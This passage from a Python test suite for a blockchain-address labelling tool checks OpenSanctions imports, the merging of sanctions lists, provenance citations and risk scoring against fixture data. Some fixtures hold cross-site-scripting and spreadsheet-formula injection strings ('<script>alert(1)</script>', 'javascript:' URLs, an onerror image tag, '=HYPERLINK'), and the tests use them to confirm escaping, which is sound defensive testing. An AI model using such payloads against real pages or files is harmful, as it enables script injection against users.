    check("a Person holder's birth date, passport, id, tax number and address are not stored anywhere",
          not any(x in dump125 for x in ("1980-02-03", "P1234567", "ID-99", "TAX-1", "Lenina")), dump125[:300])
    j125 = entities125.describe("os:NK-p")
    check("labels entity --json shows schema Person, name, aliases, countries and the sanction",
          j125 and j125["schema"] == "Person" and j125["name"] == "Ivan Example"
          and j125["alias"] == ["I. Example"] and j125["jurisdiction"] == ["ru"]
          and j125["sanctions"] == [{"authority": "FCDO", "program": "Russia", "list": "Japan MoF",
                                     "startDate": "2024-05-01", "sourceUrl": ""}]
          and j125["total"] == 1 and "birthDate" not in json125.dumps(j125), str(j125))
    for src125, key125, prog125 in zip(("us_ofac_sdn", "gb_fcdo_sanctions", "fr_tresor_gels_avoir"), G125,
                                       ("CYBER2", "Cyber", "UE 2025/389")):
        store125(src125, garantex125(src125, key125, prog125))
    g125 = labels.entity("os:NK-g")
    check("one holder named by three lists is one record with three sanctions",
          g125 and len(g125["sanctions"]) == 3
          and {s["list"] for s in g125["sanctions"]} == {"OFAC SDN", "UK FCDO", "France DG Trésor"}
          and bulk125.entity_count() == 2, f"{bulk125.entity_count()} {g125}")
    check("the more specific schema and the other list's spelling (as an alias) are kept",
          g125["schema"] == "Company" and "GARANTEX EUROPE OU" in g125["aliases"]
          and g125["name"] == "Garantex", str(g125))
    check("sanctions read in list order and the website is the record's website, not an alias",
          [s["list"] for s in g125["sanctions"]] == ["OFAC SDN", "UK FCDO", "France DG Trésor"]
          and g125["website"] == "https://garantex.org/" and not any("://" in a for a in g125["aliases"])
          and [r["id"] for r in entities125.find("garantex.org")] == ["os:NK-g"], str(g125))
    d125 = entities125.describe("garantex europe ou")
    check("labels entity finds the holder by another list's spelling and lists its three addresses",
          d125 and d125.get("id") == "os:NK-g" and d125["total"] == 3, str(d125)[:300])
    bulk125.drop_dataset("os-gb_fcdo_sanctions")
    g125b = labels.entity("os:NK-g")
    check("dropping one list removes only its sanctions from the holder; other lists' holders stay",
          g125b and {s["list"] for s in g125b["sanctions"]} == {"OFAC SDN", "France DG Trésor"}
          and labels.entity("os:NK-p") is not None, str(g125b))
finally:
    bulk125.DB_PATH, bulk125.HIDDEN_PATH = real125
    bulk125._reset()
    labels._KNOWN.clear()

section("126. update-labels --opensanctions: licence, per-source lines, OFAC copies compared (add-opensanctions 1.5)")
import pathlib as pathlib126
from chainrecon.labels import bulk as bulk126, opensanctions as os126
import chainrecon.cli as cli126
dir126 = pathlib126.Path(tempfile.mkdtemp())
real126 = (bulk126.DB_PATH, bulk126.HIDDEN_PATH, os126.requests.get)
bulk126.DB_PATH, bulk126.HIDDEN_PATH = dir126 / "bulk_labels.sqlite", dir126 / "hidden_labels.json"
bulk126._reset()
labels._KNOWN.clear()
ONLYB126 = "0x" + "c1" * 20
try:
    os126.requests.get = get123          # the stub of section 123: records every URL asked for
    FILES123.clear()
    FILES123["us_ofac_sdn"] = ("v1", GOOD123, None)
    SEEN123.clear()
    plain126 = " ".join(CliRunner().invoke(cli126.app, ["update-labels"]).output.split())
    check("without --opensanctions nothing goes to data.opensanctions.org",
          not any("opensanctions" in u for u in SEEN123) and "OpenSanctions" not in plain126
          and "CC BY-NC" not in plain126, f"{SEEN123[:5]} {plain126[:300]}")
    run126 = " ".join(CliRunner().invoke(cli126.app, ["update-labels", "--opensanctions"]).output.split())
    check("the licence is printed before the sources",
          "CC BY-NC 4.0: free for non-commercial use; commercial use needs a licence from OpenSanctions"
          in run126 and run126.index("CC BY-NC 4.0") < run126.index("OpenSanctions us_ofac_sdn"), run126[:600])
    check("each source gets a line: stored count with version and skips, or the error",
          "OpenSanctions us_ofac_sdn: 3 addresses" in run126 and "version v1" in run126
          and "XMR 1" in run126 and "OpenSanctions gb_fcdo_sanctions:" in run126
          and "no previous copy to keep" in run126, run126)
    check("a new crypto source in the catalog is named", "not imported: xx_new_crypto" in run126)
    check("the entities line counts the sanctions-list holders",
          "1 sanctions-list holders from OpenSanctions" in run126, run126[-500:])
    bulk126.replace_dataset({"dataset": "ofac-0xb10c", "title": "OFAC", "source": "0xB10C",
                             "source_kind": "official-list", "url": "", "licence": "MIT",
                             "imported_at": "2026-11-21"},
                            [{"key": k, "chain": c, "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
                              "category": "sanctioned", "upstream": "OFAC", "licence": "MIT",
                              "imported_at": "2026-11-21", "lastmod": "", "confidence": "authority_data",
                              "strength": 3, "kind": "attribution", "actor": ""}
                             for k, c in ((BTC123, "btc"), (ONLYB126, "eth"))])
    check("the two OFAC copies are compared by count",
          os126.compare_ofac() == (2, 1) and os126.compare_line().startswith(
              "OFAC copies: 2 only in OpenSanctions, 1 only in 0xB10C"), os126.compare_line())
    check("an address in either copy is sanctioned",
          all(labels.type_of(a) == "sanctioned" for a in (BTC123, TRON123, ETH123, ONLYB126)))
    again126 = " ".join(CliRunner().invoke(cli126.app, ["update-labels", "--opensanctions"]).output.split())
    check("a second run says unchanged and prints the comparison",
          "unchanged since v1 (3 addresses)" in again126 and "OFAC copies: 2 only in OpenSanctions" in again126,
          again126)
finally:
    bulk126.DB_PATH, bulk126.HIDDEN_PATH, os126.requests.get = real126
    bulk126._reset()
    labels._KNOWN.clear()

section("127. Every list that sanctions an address is named: sanctioned_by, sanctioned_as, text line (add-opensanctions 2.1)")
import pathlib as pathlib127
from chainrecon.labels import bulk as bulk127, opensanctions as os127, audit as audit127
from chainrecon import webapp as webapp127
import chainrecon.cli as cli127
dir127 = pathlib127.Path(tempfile.mkdtemp())
real127 = (bulk127.DB_PATH, bulk127.HIDDEN_PATH)
bulk127.DB_PATH, bulk127.HIDDEN_PATH = dir127 / "bulk_labels.sqlite", dir127 / "hidden_labels.json"
bulk127._reset()
labels._KNOWN.clear()
G127, B127, N127 = "0x" + "d1" * 20, "0x" + "d2" * 20, "0x" + "d3" * 20


def store127(source, key, program):
    parsed = {"wallets": [{"id": "w", "key": key, "chain": "eth", "holders": ["NK-g"], "topics": [],
                           "source_url": "", "sanctions": []}],
              "holders": {"NK-g": {"id": "NK-g", "schema": "Organization", "name": "Garantex", "aliases": [],
                                   "jurisdictions": ["ru"], "website": "", "topics": ["sanction"], "lastmod": "",
                                   "sanctions": [{"authority": f"Authority {source}", "program": program,
                                                  "startDate": "", "sourceUrl": ""}]}}, "skipped": {}}
    rows, holders = os127.rows_for(source, parsed, f"Publisher {source}", "2026-11-21", "v1")
    bulk127.replace_dataset({"dataset": os127.dataset_name(source), "title": source, "source": source,
                             "source_kind": "official-list", "url": "", "licence": os127.LICENCE,
                             "imported_at": "2026-11-21", "version": "v1"}, rows, holders=holders)


try:
    for s127, p127 in (("us_ofac_sdn", "CYBER2"), ("gb_fcdo_sanctions", "Cyber"),
                       ("fr_tresor_gels_avoir", "UE 2025/389")):
        store127(s127, G127, p127)
    bulk127.replace_dataset({"dataset": "ofac-0xb10c", "title": "OFAC", "source": "0xB10C",
                             "source_kind": "official-list", "url": "", "licence": "MIT",
                             "imported_at": "2026-11-21"},
                            [{"key": k, "chain": "eth", "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
                              "category": "sanctioned", "upstream": "OFAC", "licence": "MIT",
                              "imported_at": "2026-11-21", "lastmod": "", "confidence": "authority_data",
                              "strength": 3, "kind": "attribution", "actor": ""} for k in (G127, B127)])
    wc127 = webapp127.create_app().test_client()
    j127 = wc127.get(f"/api/label?address={G127}").get_json()
    check("Garantex on three lists: /api/label gives type sanctioned, three lists and the holder",
          j127["type"] == "sanctioned" and [s["list"] for s in j127["sanctioned_by"]]
          == ["OFAC SDN", "UK FCDO", "France DG Trésor"] and j127["sanctioned_as"] == "Garantex", str(j127))
    check("the two OFAC copies are one entry naming both datasets, with the programme; OFAC is the shown label",
          j127["sanctioned_by"][0] == {"list": "OFAC SDN", "authority": "Office of Foreign Assets Control",
                                       "program": "CYBER2", "dataset": "ofac-0xb10c, os-us_ofac_sdn"}
          and j127["label"] == "OFAC SDN (sanctioned): Garantex", str(j127))
    out127 = " ".join(CliRunner().invoke(cli127.app, ["label", G127]).output.split())
    check("the text output lists the three lists and the holder on one line",
          "Sanctioned: OFAC SDN, UK FCDO, France DG Trésor — Garantex" in out127, out127)
    why127 = " ".join(CliRunner().invoke(cli127.app, ["labels", "why", G127]).output.split())
    check("labels why prints the same line", "Sanctioned: OFAC SDN, UK FCDO, France DG Trésor — Garantex" in why127,
          why127[:400])
    b127 = labels.lookup(B127)
    check("an address only in 0xB10C's copy: one OFAC entry, no holder",
          b127["type"] == "sanctioned" and b127["sanctioned_by"] == [
              {"list": "OFAC SDN", "authority": "Office of Foreign Assets Control", "program": "",
               "dataset": "ofac-0xb10c"}] and b127["sanctioned_as"] == "", str(b127))
    n127 = wc127.get(f"/api/label?address={N127}").get_json()
    check("an address that is not sanctioned gives [] and an empty sanctioned_as",
          n127["sanctioned_by"] == [] and n127["sanctioned_as"] == "")
    p127 = audit127.provenance(G127)
    check("label provenance (case files, evidence packs) carries sanctioned_by and sanctioned_as",
          len(p127["sanctioned_by"]) == 3 and p127["sanctioned_as"] == "Garantex")
    check("trace graph nodes carry the lists", len(labels.sanctioned_by_of(G127)) == 3
          and labels.sanctioned_by_of(N127) == [])
    bulk127.hide(G127, "os-gb_fcdo_sanctions", "fixture", today="2026-11-21")
    check("a list hidden on this machine is left out",
          [s["list"] for s in labels.lookup(G127)["sanctioned_by"]] == ["OFAC SDN", "France DG Trésor"])
finally:
    bulk127.DB_PATH, bulk127.HIDDEN_PATH = real127
    bulk127._reset()
    labels._KNOWN.clear()

section("128. labels why and labels entity show each list's claim, version and licence; URLs only if http(s) (add-opensanctions 2.2)")
import json as json128, pathlib as pathlib128
from chainrecon.labels import bulk as bulk128, opensanctions as os128, entities as entities128
from chainrecon import webapp as webapp128
import chainrecon.cli as cli128
dir128 = pathlib128.Path(tempfile.mkdtemp())
real128 = (bulk128.DB_PATH, bulk128.HIDDEN_PATH)
bulk128.DB_PATH, bulk128.HIDDEN_PATH = dir128 / "bulk_labels.sqlite", dir128 / "hidden_labels.json"
bulk128._reset()
labels._KNOWN.clear()
A128 = "0x" + "e1" * 20
EVIL128 = "<script>alert(1)</script>"
try:
    parsed128 = {"wallets": [{"id": "w", "key": A128, "chain": "eth", "holders": ["NK-x"], "topics": [],
                              "source_url": "", "sanctions": []}],
                 "holders": {"NK-x": {"id": "NK-x", "schema": "Person", "name": "Evil Person",
                                      "aliases": [EVIL128], "jurisdictions": ["ru"], "website": "",
                                      "topics": ["sanction"], "lastmod": "",
                                      "sanctions": [{"authority": "Foreign, Commonwealth & Development Office",
                                                     "program": "Russia", "startDate": "2024-05-01",
                                                     "sourceUrl": "javascript:alert(1)"}]}},
                 "skipped": {}}
    rows128, holders128 = os128.rows_for("gb_fcdo_sanctions", parsed128,
                                         "Foreign, Commonwealth & Development Office", "2026-11-21", "20261121-x")
    bulk128.replace_dataset({"dataset": "os-gb_fcdo_sanctions", "title": "OpenSanctions — UK", "source": "os",
                             "source_kind": "official-list", "url": "", "licence": os128.LICENCE,
                             "imported_at": "2026-11-21", "version": "20261121-x"}, rows128, holders=holders128)
    why128 = " ".join(CliRunner().invoke(cli128.app, ["labels", "why", A128]).output.split())
    check("labels why shows the list, authority, programme and start date of the row",
          "listed by : UK FCDO — Foreign, Commonwealth & Development Office; programme Russia; since 2024-05-01"
          in why128, why128)
    check("labels why shows the OpenSanctions version and the CC BY-NC 4.0 licence with the publisher",
          "OpenSanctions version 20261121-x" in why128
          and "licence : CC BY-NC 4.0 (OpenSanctions)" in why128
          and "upstream : Foreign, Commonwealth & Development Office" in why128, why128)
    check("a javascript: URL is not shown", "javascript" not in why128 and "list entry" not in why128, why128)
    j128 = entities128.describe("os:NK-x")
    check("labels entity --json: schema Person, the hostile alias as plain text, no javascript: URL",
          j128["schema"] == "Person" and EVIL128 in j128["alias"]
          and j128["sanctions"][0]["sourceUrl"] == "" and j128["sanctions"][0]["program"] == "Russia", str(j128))
    api128 = webapp128.create_app().test_client().get("/api/entity?q=os:NK-x")
    check("GET /api/entity returns the holder as JSON text with its sanctions",
          api128.status_code == 200 and api128.get_json()["alias"] == [EVIL128]
          and api128.get_json()["schema"] == "Person", api128.get_data(as_text=True)[:300])
    ent128 = " ".join(CliRunner().invoke(cli128.app, ["labels", "entity", "os:NK-x"]).output.split())
    off128 = " ".join(CliRunner().invoke(cli128.app, ["--offline", "labels", "entity", "os:NK-x"]).output.split())
    check("labels entity prints the schema and the sanction; --offline prints the same",
          "Evil Person (os:NK-x) — Person" in ent128 and "sanction: UK FCDO; Foreign, Commonwealth" in ent128
          and EVIL128 in ent128 and ent128 == off128, f"{ent128} || {off128}")
finally:
    bulk128.DB_PATH, bulk128.HIDDEN_PATH = real128
    bulk128._reset()
    labels._KNOWN.clear()

section("129. OpenSanctions cited in reports and evidence packs; the side panel lists the sanctioning lists (add-opensanctions 2.3)")
import pathlib as pathlib129, re
from chainrecon.labels import bulk as bulk129, opensanctions as os129, audit as audit129
from chainrecon import report as report129, webapp as webapp129
dir129 = pathlib129.Path(tempfile.mkdtemp())
real129 = (bulk129.DB_PATH, bulk129.HIDDEN_PATH)
bulk129.DB_PATH, bulk129.HIDDEN_PATH = dir129 / "bulk_labels.sqlite", dir129 / "hidden_labels.json"
bulk129._reset()
labels._KNOWN.clear()
A129 = "0x" + "f1" * 20
EVIL129 = "Evil <img src=x onerror=alert(1)> | =HYPERLINK(1)"
try:
    for src129, pub129 in (("us_ofac_sdn", "Office of Foreign Assets Control"),
                           ("jp_mof_sanctions", "Ministry of Finance")):
        parsed129 = {"wallets": [{"id": "w", "key": A129, "chain": "eth", "holders": ["NK-e"], "topics": [],
                                  "source_url": "", "sanctions": []}],
                     "holders": {"NK-e": {"id": "NK-e", "schema": "Organization", "name": EVIL129, "aliases": [],
                                          "jurisdictions": [], "website": "", "topics": [], "lastmod": "",
                                          "sanctions": []}}, "skipped": {}}
        rows129, holders129 = os129.rows_for(src129, parsed129, pub129, "2026-11-21", "v1")
        bulk129.replace_dataset({"dataset": os129.dataset_name(src129), "title": src129, "source": src129,
                                 "source_kind": "official-list", "url": "", "licence": os129.LICENCE,
                                 "imported_at": "2026-11-21", "version": "v1"}, rows129, holders=holders129)
    p129 = audit129.provenance(A129)
    check("the provenance note cites OpenSanctions once per publisher",
          "OpenSanctions (CC BY-NC 4.0), source: Office of Foreign Assets Control" in p129["note"]
          and "OpenSanctions (CC BY-NC 4.0), source: Ministry of Finance" in p129["note"]
          and p129["note"].count("source: Office of Foreign Assets Control") == 1
          and "OpenSanctions version v1" in p129["note"], p129["note"])
    check("the provenance note carries the sanctions line",
          f"Sanctioned: OFAC SDN, Japan MoF — {EVIL129}" in p129["note"], p129["note"])
    md129 = "".join(report129._md_provenance({"label_evidence": {A129: p129}, "subject": A129, "chain": "eth"}))
    check("the Markdown case file cites OpenSanctions and escapes the holder's name",
          "OpenSanctions (CC BY\\-NC 4.0)" in md129 or "OpenSanctions (CC BY-NC 4.0)" in md129)
    check("the Markdown case file cannot open raw HTML or a new cell from the holder's name",
          not re.search(r"(?<!\\)<img", md129) and "\\<img" in md129 and "\\| =HYPERLINK" in md129, md129[-400:])
    bulk129.hide(A129, "os-jp_mof_sanctions", "fixture", today="2026-11-21")
    check("a hidden list is no longer cited",
          "source: Ministry of Finance" not in audit129.provenance(A129)["note"]
          and "source: Office of Foreign Assets Control" in audit129.provenance(A129)["note"],
          audit129.provenance(A129)["note"])
    prof129 = webapp129.create_app().test_client().get(f"/api/label?address={A129}").get_json()
    check("the page receives the lists and the holder as JSON text",
          prof129["sanctioned_by"][0]["list"] == "OFAC SDN" and prof129["sanctioned_as"] == EVIL129)
    html129 = (pathlib129.Path(webapp129.__file__).parent / "web" / "index.html").read_text(encoding="utf-8")
    check("the side panel shows the lists and the holder through esc()",
          "kv('sanctioned by',(p.sanctioned_by||[]).map(s=>`<span title=\"${esc(s.authority)}" in html129
          and "${esc(s.list)}</span>`).join(', ')+(p.sanctioned_as?` — ${esc(p.sanctioned_as)}`:'')" in html129)
finally:
    bulk129.DB_PATH, bulk129.HIDDEN_PATH = real129
    bulk129._reset()
    labels._KNOWN.clear()

# ---------------------------------------------------------------- risk engine
section("130. Risk categories: vocabulary, weights, programme and source-category mapping (add-risk-engine 1.1)")
from chainrecon import risk as risk130
check("the vocabulary and weights are fixed",
      list(risk130.WEIGHTS.items()) == [("sanctions", 100), ("dprk", 100), ("terrorism", 100), ("mixer", 90),
                                        ("ransomware", 85), ("hack", 85), ("darknet", 85), ("scam", 85),
                                        ("high-risk-exchange", 70)])
for ds130, prog130, want130 in (
        ("os-us_ofac_sdn", "DPRK3", ["sanctions", "dprk"]),
        ("os-us_ofac_sdn", "SDGT", ["sanctions", "terrorism"]),
        ("os-us_ofac_sdn", "FTO", ["sanctions", "terrorism"]),
        ("os-us_ofac_sdn", "CYBER2", ["sanctions"]),
        ("os-us_ofac_sdn", "ILLICIT-DRUGS-EO14059", ["sanctions"]),
        ("os-us_ofac_sdn", "SDGT; DPRK4", ["sanctions", "dprk", "terrorism"]),
        ("os-gb_fcdo_sanctions", "The Counter-Terrorism (Sanctions) (EU Exit) Regulations 2019", ["sanctions", "terrorism"]),
        ("os-gb_fcdo_sanctions", "The Russia (Sanctions) (EU Exit) Regulations 2019", ["sanctions"]),
        ("os-il_mod_crypto", "FO 43/25: FO (Forfeiture)", ["sanctions", "terrorism"]),
        ("ofac-0xb10c", "", ["sanctions"])):
    check(f"official row {ds130} {prog130 or '(no programme)'} gives {', '.join(want130)}",
          risk130.program_categories(ds130, prog130) == want130, str(risk130.program_categories(ds130, prog130)))
for ds130, cat130, typ130, want130 in (
        ("ransomwhere", "ransomware: Locky", "scam", "ransomware"),
        ("graphsense-tagpacks", "ransomware", "scam", "ransomware"),
        ("wallet-attribution", "hack", "scam", "hack"),
        ("os-us_fbi_lazarus_crypto", "hack", "scam", "hack"),
        ("graphsense-tagpacks", "service_hack", "scam", "hack"),
        ("eth-labels", "bybit-exploit, heist", "scam", "hack"),
        ("eth-labels", "phish-hack", "scam", "scam"),
        ("wallet-attribution", "darknet", "unknown", "darknet"),
        ("graphsense-tagpacks", "dark_web", "unknown", "darknet"),
        ("graphsense-tagpacks", "market", "unknown", None),
        ("wallet-attribution", "extremism", "unknown", "terrorism"),
        ("graphsense-tagpacks", "terrorism", "unknown", "terrorism"),
        ("scamsniffer", "phishing", "scam", "scam"),
        ("", "", "mixer", "mixer"),
        ("wallet-attribution", "exchange", "exchange", None),
        ("", "", "bridge", None)):
    check(f"shown label {ds130 or 'curated'} '{cat130}' ({typ130}) gives {want130}",
          risk130.label_category(ds130, cat130, typ130) == want130, str(risk130.label_category(ds130, cat130, typ130)))
e130 = [risk130.entry("hack", "x", "hack"), risk130.entry("sanctions", "a", "OFAC SDN", hidden=True),
        risk130.entry("dprk", "b", "OFAC SDN · DPRK3"), risk130.entry("sanctions", "c", "UK FCDO")]
o130 = risk130.ordered(e130)
check("entries are one per category, by weight then vocabulary order, a shown row before a hidden one",
      [e["category"] for e in o130] == ["sanctions", "dprk", "hack"] and o130[0]["dataset"] == "c"
      and not o130[0]["hidden"], str(o130))
check("the score is the maximum, never a sum",
      risk130.score(40, []) == 40 and risk130.score(20, [risk130.entry("high-risk-exchange", "d", "x")]) == 70
      and risk130.score(85, e130) == 100)
check("the basis names the list and the programme",
      risk130.basis("OFAC SDN", "DPRK3") == "OFAC SDN · DPRK3" and risk130.basis("OFAC SDN") == "OFAC SDN")

section("131. Categories over every row of an address: sanctions fail closed (add-risk-engine 1.2)")
import json as json131, pathlib as pathlib131
from chainrecon.labels import bulk as bulk131
dir131 = pathlib131.Path(tempfile.mkdtemp())
real131 = (bulk131.DB_PATH, bulk131.HIDDEN_PATH)
bulk131.DB_PATH, bulk131.HIDDEN_PATH = dir131 / "bulk_labels.sqlite", dir131 / "hidden_labels.json"
bulk131._reset()
labels._KNOWN.clear()
CUR131, DIS131, HID131, COM131, JP131, FBI131, HEU131, IL131 = ("0x" + f"{i:02x}" * 20 for i in range(0xb1, 0xb9))


def row131(key, typ="sanctioned", category="", actor="", sanction=None, strength=3, kind="attribution", name="row"):
    return {"key": key, "chain": "eth", "name": name, "type": typ, "category": category, "upstream": "",
            "licence": "", "imported_at": "2026-11-21", "lastmod": "", "confidence": "", "strength": strength,
            "kind": kind, "actor": actor, "sanction": json131.dumps(sanction) if sanction else ""}


def store131(dataset, kind, rows):
    bulk131.replace_dataset({"dataset": dataset, "title": dataset, "source": dataset, "source_kind": kind,
                             "url": "", "licence": "", "imported_at": "2026-11-21"}, rows)


try:
    store131("ofac-0xb10c", "official-list", [row131(CUR131), row131(DIS131), row131(HID131)])
    store131("os-jp_mof_sanctions", "official-list",
             [row131(JP131, actor="os:NK-laz", sanction={"list": "Japan MoF", "program": "asset freeze"})])
    store131("os-il_mod_crypto", "official-list",
             [row131(IL131, sanction={"list": "Israel NBCTF", "program": "FO 43/25: FO (Forfeiture)"})])
    store131("os-us_fbi_lazarus_crypto", "official-list",
             [row131(FBI131, typ="scam", category="hack", actor="os:NK-laz")])
    store131("scamsniffer", "community", [row131(COM131, typ="scam", category="phishing", strength=1)])
    store131("graphsense-tagpacks", "research",
             [row131(HEU131, typ="mixer", category="coinjoin", strength=0, kind="heuristic")])
    labels._KNOWN[CUR131] = {"name": "Curated Exchange", "type": "exchange", "source": "fixture"}
    labels._KNOWN[DIS131] = {"name": "Curated Mixer", "type": "mixer", "source": "fixture", "disputed": "wrong"}
    labels._KNOWN[COM131] = {"name": "Exchange hot wallet", "type": "exchange", "source": "fixture"}
    bulk131.hide(HID131, "ofac-0xb10c", "fixture", today="2026-11-21")

    def cats131(a):
        return [(e["category"], e["dataset"], e["hidden"]) for e in labels.risk_categories(a)]
    check("a curated exchange that OFAC lists keeps its type and gets sanctions",
          labels.type_of(CUR131) == "exchange" and cats131(CUR131) == [("sanctions", "ofac-0xb10c", False)],
          str(cats131(CUR131)))
    check("a disputed curated entry gives nothing of its own; the OFAC row still gives sanctions",
          cats131(DIS131) == [("sanctions", "ofac-0xb10c", False)], str(cats131(DIS131)))
    check("a hidden OFAC row still gives sanctions, marked hidden",
          labels.lookup(HID131) is None and cats131(HID131) == [("sanctions", "ofac-0xb10c", True)],
          str(cats131(HID131)))
    check("a community phishing row under a curated exchange gives no category",
          cats131(COM131) == [], str(cats131(COM131)))
    check("a heuristic row gives no category", cats131(HEU131) == [], str(cats131(HEU131)))
    check("the FBI list gives dprk and hack",
          cats131(FBI131) == [("dprk", "os-us_fbi_lazarus_crypto", False), ("hack", "os-us_fbi_lazarus_crypto", False)],
          str(cats131(FBI131)))
    check("Japan's wallet of the FBI list's holder gets sanctions and dprk",
          [c for c, _, _ in cats131(JP131)] == ["sanctions", "dprk"], str(cats131(JP131)))
    il131 = labels.risk_categories(IL131)
    check("an Israeli order gives sanctions and terrorism, the order number in the basis",
          [e["category"] for e in il131] == ["sanctions", "terrorism"]
          and il131[1]["basis"] == "Israel NBCTF · FO 43/25: FO (Forfeiture)", str(il131))
finally:
    bulk131.DB_PATH, bulk131.HIDDEN_PATH = real131
    bulk131._reset()
    labels._KNOWN.clear()

section("132. The score is the maximum of type and categories; sanctioned_by whatever label is shown (add-risk-engine 1.3)")
import json as json132, pathlib as pathlib132
from chainrecon.labels import bulk as bulk132
dir132 = pathlib132.Path(tempfile.mkdtemp())
real132 = (bulk132.DB_PATH, bulk132.HIDDEN_PATH)
bulk132.DB_PATH, bulk132.HIDDEN_PATH = dir132 / "bulk_labels.sqlite", dir132 / "hidden_labels.json"
bulk132._reset()
labels._KNOWN.clear()
CUR132, BRI132, DARK132, HID132, FBI132, RAN132 = ("0x" + f"{i:02x}" * 20 for i in range(0xc1, 0xc7))


def row132(key, typ, category="", dataset_kind="", strength=3, actor=""):
    return {"key": key, "chain": "eth", "name": "row", "type": typ, "category": category, "upstream": "",
            "licence": "", "imported_at": "2026-11-21", "lastmod": "", "confidence": "", "strength": strength,
            "kind": "attribution", "actor": actor}


def store132(dataset, kind, rows):
    bulk132.replace_dataset({"dataset": dataset, "title": dataset, "source": dataset, "source_kind": kind,
                             "url": "", "licence": "", "imported_at": "2026-11-21"}, rows)


try:
    store132("ofac-0xb10c", "official-list", [row132(CUR132, "sanctioned"), row132(HID132, "sanctioned")])
    store132("wallet-attribution", "aggregator", [row132(DARK132, "unknown", "darknet", strength=2)])
    store132("ransomwhere", "community", [row132(RAN132, "scam", "ransomware: Locky", strength=1)])
    store132("os-us_fbi_lazarus_crypto", "official-list", [row132(FBI132, "scam", "hack", actor="os:NK-laz")])
    labels._KNOWN[CUR132] = {"name": "Curated Exchange", "type": "exchange", "source": "fixture"}
    labels._KNOWN[BRI132] = {"name": "Some Bridge", "type": "bridge", "source": "fixture"}
    bulk132.hide(HID132, "ofac-0xb10c", "fixture", today="2026-11-21")
    c132 = labels.lookup(CUR132)
    check("a curated exchange OFAC lists: type exchange, risk 100, sanctioned_by OFAC SDN, the Sanctioned line",
          c132["type"] == "exchange" and labels.risk_score(CUR132) == 100
          and [s["list"] for s in c132["sanctioned_by"]] == ["OFAC SDN"]
          and labels.sanctions_line(c132).startswith("Sanctioned: OFAC SDN"), str(c132))
    check("a bridge with no category keeps 40", labels.risk_score(BRI132) == 40
          and labels.lookup(BRI132)["risk_categories"] == [] and labels.lookup(BRI132)["sanctioned_by"] == [])
    check("a darknet row (type unknown) scores 85", labels.type_of(DARK132) == "unknown"
          and labels.risk_score(DARK132) == 85)
    check("a ransomware row keeps type scam and scores 85 with category ransomware",
          labels.type_of(RAN132) == "scam" and labels.risk_score(RAN132) == 85
          and labels.lookup(RAN132)["risk_categories"][0]["basis"] == "ransomware: Locky")
    check("an FBI-only Lazarus wallet: type scam, risk 100, no Sanctioned line",
          labels.type_of(FBI132) == "scam" and labels.risk_score(FBI132) == 100
          and labels.sanctions_line(labels.lookup(FBI132)) == "")
    check("a hidden OFAC row with no label shown still scores 100",
          labels.lookup(HID132) is None and labels.risk_score(HID132) == 100)
finally:
    bulk132.DB_PATH, bulk132.HIDDEN_PATH = real132
    bulk132._reset()
    labels._KNOWN.clear()

section("133. Curated high-risk exchanges: a flag with a source adds the category, never the type (add-risk-engine 1.4)")
import json as json133, pathlib as pathlib133
from chainrecon.labels import bulk as bulk133, audit as audit133
cur133 = labels.curated_entities()
check("Garantex, Grinex, SUEX, Chatex, Cryptex, Bitzlato, Huione and MEXC are flagged with an official source",
      all(cur133[i]["risk"] == "high-risk-exchange" and cur133[i]["risk_source"]
          for i in ("cr:garantex", "cr:grinex", "cr:suex", "cr:chatex", "cr:cryptex", "cr:bitzlato", "cr:huione",
                    "cr:mexc")))
check("MEXC keeps its name, website and same_as; only the flag is added",
      cur133["cr:mexc"]["name"] == "MEXC" and cur133["cr:mexc"]["same_as"] == ["mxc"]
      and "sb0685" in cur133["cr:mexc"]["risk_source"])
check("only GraphSense ids that exist are linked; cryptexfinance (a DeFi index) is not Cryptex",
      cur133["cr:garantex"]["same_as"] == ["garantex"] and cur133["cr:chatex"]["same_as"] == ["chatex"]
      and cur133["cr:bitzlato"]["same_as"] == ["bitzlato"] and cur133["cr:cryptex"]["same_as"] == [])
dir133 = pathlib133.Path(tempfile.mkdtemp())
real133 = (bulk133.DB_PATH, bulk133.HIDDEN_PATH)
bulk133.DB_PATH, bulk133.HIDDEN_PATH = dir133 / "bulk_labels.sqlite", dir133 / "hidden_labels.json"
bulk133._reset()
labels._KNOWN.clear()
GAR133, NOSRC133, PLAIN133 = "0x" + "d1" * 20, "0x" + "d2" * 20, "0x" + "d3" * 20
try:
    bulk133.replace_dataset({"dataset": "graphsense-tagpacks", "title": "GraphSense", "source": "GraphSense",
                             "source_kind": "research", "url": "", "licence": "MIT", "imported_at": "2026-11-21"},
                            [{"key": k, "chain": "eth", "name": n, "type": "exchange", "category": "exchange",
                              "upstream": "", "licence": "MIT", "imported_at": "2026-11-21", "lastmod": "",
                              "confidence": "", "strength": 2, "kind": "attribution", "actor": a}
                             for k, n, a in ((GAR133, "Garantex", "garantex"), (NOSRC133, "Flagged", "cr:nosource"),
                                             (PLAIN133, "KuCoin", "kucoin"))])
    labels._ENTITIES["cr:nosource"] = dict(cur133["cr:garantex"], id="cr:nosource", name="No Source",
                                           same_as=[], risk_source="")
    g133 = labels.lookup(GAR133)
    check("a GraphSense garantex row: type exchange, entity cr:garantex, category high-risk-exchange, risk 70",
          g133["type"] == "exchange" and g133["entity"]["id"] == "cr:garantex"
          and [e["category"] for e in g133["risk_categories"]] == ["high-risk-exchange"]
          and g133["risk_categories"][0]["basis"].startswith("cr:garantex — OFAC designation 2022-04-05")
          and labels.risk_score(GAR133) == 70, str(g133.get("risk_categories")))
    check("a flag without a source gives nothing", labels.lookup(NOSRC133)["risk_categories"] == []
          and labels.risk_score(NOSRC133) == 20)
    check("an unflagged exchange keeps 20", labels.risk_score(PLAIN133) == 20)
    a133 = audit133.audit()
    check("labels audit lists flagged records and the one without a source",
          any(f["id"] == "cr:garantex" for f in a133["risk_flagged"])
          and [f["id"] for f in a133["risk_unsourced"]] == ["cr:nosource"], str(a133["risk_unsourced"]))
finally:
    labels._ENTITIES.pop("cr:nosource", None)
    bulk133.DB_PATH, bulk133.HIDDEN_PATH = real133
    bulk133._reset()
    labels._KNOWN.clear()

section("134. Sanctions screening status: not loaded, fresh, stale (add-risk-engine 1.5)")
import pathlib as pathlib134
from chainrecon import risk as risk134
from chainrecon.labels import bulk as bulk134
dir134 = pathlib134.Path(tempfile.mkdtemp())
real134 = (bulk134.DB_PATH, bulk134.HIDDEN_PATH)
bulk134.DB_PATH, bulk134.HIDDEN_PATH = dir134 / "bulk_labels.sqlite", dir134 / "hidden_labels.json"
bulk134._reset()


def meta134(name, date):
